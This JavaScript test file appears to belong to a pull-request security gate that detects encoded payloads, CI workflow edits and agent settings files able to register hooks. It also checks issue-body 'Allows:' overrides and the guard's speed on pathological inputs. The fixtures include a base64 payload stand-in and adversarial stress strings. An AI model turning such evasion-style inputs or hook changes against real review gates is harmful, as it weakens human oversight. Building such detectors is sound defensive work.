  const spread = Array.from({ length: 32000 }, (_, i) => (i % 7 ? " : 1," : '-"x": 1,'));
  const hostile = {
    "import(a on 32,000 lines": [added(Array(32000).fill("import(a"))],
    "import( 32,000 times on one line": [added(["import(".repeat(32000)])],
    "a package.json hunk with no added line": [{ filename: "package.json", status: "modified", patch: `@@ -1,32000 +1,27428 @@\n${spread.join("\n")}` }],
  };
  for (const [input, files] of Object.entries(hostile)) {
    const started = performance.now();
    assert.ok(guarded(files).length > 0, input);
    assert.ok(performance.now() - started < 2000, `${input}: ${Math.round(performance.now() - started)} ms`);
  }
});

test("AC-1470-4: WHEN the issue has Allows: encoded or Allows: ci <path> THEN only that file's finding passes", unixOnly, () => {
  const payload = `const p = "${B64.slice(0, 200)}"`;
  const two = [...code(payload), entry("src/b.ts", [" x()", `+${payload}`])];
  const r = gate(two, { body: "Goal.\n\nAllows: encoded src/a.ts\n" });
  fails(r);
  assert.deepEqual(families(r), ["src/b.ts:2 encoded base64 run"]);
  assert.match(r.stdout, /^allowed src\/a\.ts:2 encoded by issue #5$/m);
  const one = gate(code(payload), { body: "Allows: encoded src/a.ts" });
  passes(one);
  assert.match(one.stdout, /^allowed src\/a\.ts:2 encoded by issue #5\nLane: risky\b/m);
  const workflow = [entry(".github/workflows/x.yml", ["+on: push"], { status: "added" })];
  const ci = gate(workflow, { body: "Allows: ci .github/workflows/x.yml" });
  passes(ci);
  assert.match(ci.stdout, /^allowed \.github\/workflows\/x\.yml ci by issue #5$/m);
  for (const body of ["Allows: encoded .github/workflows/x.yml", "Allows: secret .github/workflows/x.yml", "Allows: ci .github/workflows", "> Allows: ci .github/workflows/x.yml", "```\nAllows: ci .github/workflows/x.yml\n```"]) {
    fails(gate(workflow, { body }));
  }
  fails(gate(code(payload), { body: "Allows: ci src/a.ts" }));
  assert.deepEqual([...allowLines("Allows: ci a.yml\nAllows: encoded b.ts\nAllows: secret C\n<!-- Allows: ci d.yml -->", "ci")], ["a.yml"]);
  assert.deepEqual([...allowLines("Allows: ci a.yml\nAllows: secret C")], ["C"]);
});

// #1472: an agent settings file can wire up hooks and commands, so it counts under `ci` like the hooks themselves.
const SETTINGS = [".claude/settings.json", ".claude/settings.local.json", ".codex/hooks.json"];
const settingsChanges = (path) => [
  entry(path, ["+{", '+  "hooks": {}', "+}"], { status: "added" }),
  entry(path, [" {", '-  "permissions": {}', '+  "hooks": { "Stop": [] }', " }"]),
  entry(path, ["-{", "-}"], { status: "removed" }),
];

test("AC-1472-1: WHEN a PR changes .claude/settings.json and the issue has no Allows: ci line THEN the check fails, naming the path", unixOnly, () => {
  const r = gate([entry(".claude/settings.json", [" {", '+  "hooks": { "Stop": [] },', '   "permissions": {}', " }"])]);
  fails(r);
  assert.deepEqual(families(r), [".claude/settings.json ci .claude/settings.json"]);
  assert.match(r.stdout, /^Lane: risky\b/m);
  // Each settings file, added, changed or deleted, with or without an allow-line for another path.
  for (const path of SETTINGS) {
    for (const file of settingsChanges(path)) assert.deepEqual(caught([file]), [`${path} ci ${path}`], `${path} ${file[4]}`);
    fails(gate([settingsChanges(path)[1]], { body: "Allows: ci .claude/settings.other.json" }));
  }
  assert.deepEqual(caught([[".claude/settings.local.json", 0, 0, "", "modified"]]), [".claude/settings.local.json ci .claude/settings.local.json"], "no patch is needed");
  // Files beside them that no agent reads as settings stay out.
  assert.deepEqual(caught([entry(".claude/settings.json.md", [" x", "+y"]), entry("docs/claude-settings.json", [" x", "+y"]), entry(".claude/skills/a/settings.md", [" x", "+y"])]), []);
});

test("AC-1472-2: WHEN the issue has Allows: ci .claude/settings.json THEN the finding passes, printed as an allowed finding", unixOnly, () => {
  const change = [entry(".claude/settings.json", [" {", '+  "hooks": { "Stop": [] },', '   "permissions": {}', " }"])];
  const r = gate(change, { body: "Goal.\n\nAllows: ci .claude/settings.json\n" });
  passes(r);
  assert.match(r.stdout, /^allowed \.claude\/settings\.json ci by issue #5$/m);
  assert.match(r.stdout, /^Lane: risky\b/m);
  for (const body of ["Allows: encoded .claude/settings.json", "Allows: secret .claude/settings.json", "Allows: ci .claude", "Allows: ci .claude/settings.local.json"]) {
    const r2 = gate(change, { body });
    assert.equal(r2.status, 1, body);
  }
  passes(gate([settingsChanges(".claude/settings.local.json")[0]], { body: "Allows: ci .claude/settings.local.json" }));
  passes(gate([settingsChanges(".codex/hooks.json")[1]], { body: "Allows: ci .codex/hooks.json" }));
});

test("AC-1472-3: WHEN a PR renames a file into .claude/settings.json THEN the check fails", unixOnly, () => {
  const renamed = entry(".claude/settings.json", [" {", '+  "hooks": {}', " }"], { previous: "docs/settings-example.json" });
  const r = gate([renamed], { body: "Allows: ci docs/settings-example.json" });
  fails(r);
  assert.deepEqual(families(r), [".claude/settings.json ci .claude/settings.json"]);
  // A pure rename, with no patch, counts too.
  assert.deepEqual(caught([[".claude/settings.json", 0, 0, "docs/settings-example.json", "renamed"]]), [".claude/settings.json ci .claude/settings.json"]);
  // Renamed away, the old name still counts.
  assert.deepEqual(caught([["docs/old-settings.json", 0, 0, ".claude/settings.json", "renamed"]]), [".claude/settings.json ci .claude/settings.json"]);
});

test("AC-1470-5, AC-1932-4: WHEN the skills are synced THEN the copies match and each holds the encoded and ci rules", async () => {
  const text = (path) => readFileSync(new URL(`../../${path}`, import.meta.url), "utf8");
  const SCRIPTS_AT = ".agents/skills/coordinate/scripts";
  // Each copy is imported by a literal, the form the check itself lets a test use.
  const copies = {
    ".claude/skills/coordinate/scripts": () => import(new URL("../../.claude/skills/coordinate/scripts/exfil-guarded.mjs", import.meta.url)),
    "plugin/cli/kit/files/core/.agents/skills/coordinate/scripts": () => import(new URL("../../plugin/cli/kit/files/core/.agents/skills/coordinate/scripts/exfil-guarded.mjs", import.meta.url)),
    "plugin/cli/kit/files/core/.claude/skills/coordinate/scripts": () => import(new URL("../../plugin/cli/kit/files/core/.claude/skills/coordinate/scripts/exfil-guarded.mjs", import.meta.url)),
  };
  for (const [copy, load] of Object.entries(copies)) {
    for (const name of ["exfil.mjs", "exfil-guarded.mjs", "html-comments.mjs"]) assert.equal(text(`${copy}/${name}`), text(`${SCRIPTS_AT}/${name}`), `${copy}/${name}`);
    const rules = await load();
    assert.equal(typeof rules.guarded, "function", copy);
    assert.equal(rules.guarded([{ filename: ".husky/x", status: "added", additions: 1, deletions: 0, patch: "@@ -0,0 +1 @@\n+x" }]).length, 1, copy);
  }
});
